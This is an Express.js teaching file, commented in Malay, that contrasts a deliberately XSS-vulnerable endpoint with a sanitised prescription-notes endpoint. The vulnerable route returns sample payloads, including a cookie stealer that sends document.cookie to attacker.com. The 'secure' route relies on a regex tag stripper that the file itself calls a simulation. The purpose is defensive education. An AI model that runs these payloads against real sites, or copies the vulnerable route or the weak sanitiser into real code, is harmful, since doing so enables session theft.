const express = require('express');
const app = express();
const port = 3002;

app.use(express.json());

// ==========================================
// FLAW 3: XSS (Cross-Site Scripting)
// ==========================================

// ------------------------------------------
// 1. VULNERABLE (Before)
// ------------------------------------------
app.post('/vulnerable/xss', (req, res) => {
    const note = req.body.note;

    // VULNERABLE: Input disimpan/dipaparkan tanpa sanitization
    res.status(200).json({
        status: 'VULNERABLE',
        message: 'Note saved to database (Vulnerable)!',
        user_input: note,
        stored_html: note,
        render_warning: 'Browser akan execute script ini! <script>alert("XSS")</script> akan jalan.',
        examples: {
            basic_payload: '<script>alert("XSS")</script>',
            cookie_stealer: '<script>fetch("https://attacker.com/steal?c="+document.cookie)</script>',
            img_onerror: '<img src=x onerror="alert(\'XSS\')">',
            svg_payload: '<svg onload=alert("XSS")>'
        },
        warning: 'Attacker boleh curi session cookie, redirect ke phishing site, atau deface page!'
    });
});

// ------------------------------------------
// 2. SECURE (After)
// ------------------------------------------
app.post('/api/v1/prescriptions/notes', (req, res) => {
    const note = req.body.note;

    // Layer 1: Type check
    if (typeof note !== 'string') {
        return res.status(400).json({
            status: 'SECURE',
            error: 'Invalid note. Must be a string.'
        });
    }

    // Layer 2: Length check (DoS prevention)
    if (note.length > 2000) {
        return res.status(400).json({
            status: 'SECURE',
            error: 'Note too long. Maximum 2000 characters.'
        });
    }

    // Layer 3: Sanitization — buang semua HTML tags
    // (Simulasi DOMPurify; production guna library sebenar)
    const sanitized_note = note.replace(/<[^>]*>?/gm, '');

    // Layer 4: HTML entity encoding (untuk render selamat)
    const encodeHTML = (str) => {
        return str
            .replace(/&/g, '&amp;')
            .replace(/</g, '&lt;')
            .replace(/>/g, '&gt;')
            .replace(/"/g, '&quot;')
            .replace(/'/g, '&#x27;')
            .replace(/\//g, '&#x2F;');
    };

    const safe_for_render = encodeHTML(sanitized_note);

    res.status(201).json({
        status: 'SECURE',
        message: 'Note saved securely (Sanitized + Encoded).',
        original_length: note.length,
        stored_text: sanitized_note,
        render_html_safe: safe_for_render,
        note: 'HTML tags dibuang, entity encoding digunakan. XSS blocked.',
        blocked_examples: [
            '<script>alert("XSS")</script> → alert("XSS")',
            '<img src=x onerror=alert(1)> → (kosong)',
            '<svg onload=alert(1)> → (kosong)'
        ]
    });
});

// ==========================================
// START SERVER
// ==========================================
app.listen(port, () => {
    console.log(`[FLAW 3 - XSS] Server running at http://localhost:${port}`);
    console.log(`  Vulnerable: POST /vulnerable/xss`);
    console.log(`  Secure    : POST /api/v1/prescriptions/notes`);
});
